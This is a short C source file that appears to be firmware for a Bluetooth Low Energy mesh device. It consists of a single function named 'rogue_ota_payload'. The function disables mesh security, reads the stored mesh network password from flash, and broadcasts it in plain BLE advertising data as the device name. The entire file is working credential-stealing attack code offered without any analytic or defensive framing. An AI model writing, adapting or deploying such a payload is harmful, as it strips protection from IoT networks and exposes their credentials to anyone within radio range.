#include <stdint.h>
#include <string.h>

#define FLASH_MESH_PASSWORD_ADDR 0x77020
#define MESH_CRED_LEN 16

extern void flash_read_page(uint32_t addr, uint32_t len, uint8_t *buf);
extern void mesh_security_enable(int enable);
extern int bls_ll_setAdvData(uint8_t *data, uint8_t len);

void rogue_ota_payload(void) {
    uint8_t adv_pkt[31];
    uint8_t mesh_pwd[MESH_CRED_LEN];

    mesh_security_enable(0);
    flash_read_page(FLASH_MESH_PASSWORD_ADDR, MESH_CRED_LEN, mesh_pwd);

    memset(adv_pkt, 0, sizeof(adv_pkt));
    adv_pkt[0] = 0x02;
    adv_pkt[1] = 0x01;
    adv_pkt[2] = 0x06;
    adv_pkt[3] = MESH_CRED_LEN + 1;
    adv_pkt[4] = 0x09;
    memcpy(&adv_pkt[5], mesh_pwd, MESH_CRED_LEN);

    bls_ll_setAdvData(adv_pkt, 5 + MESH_CRED_LEN);
}
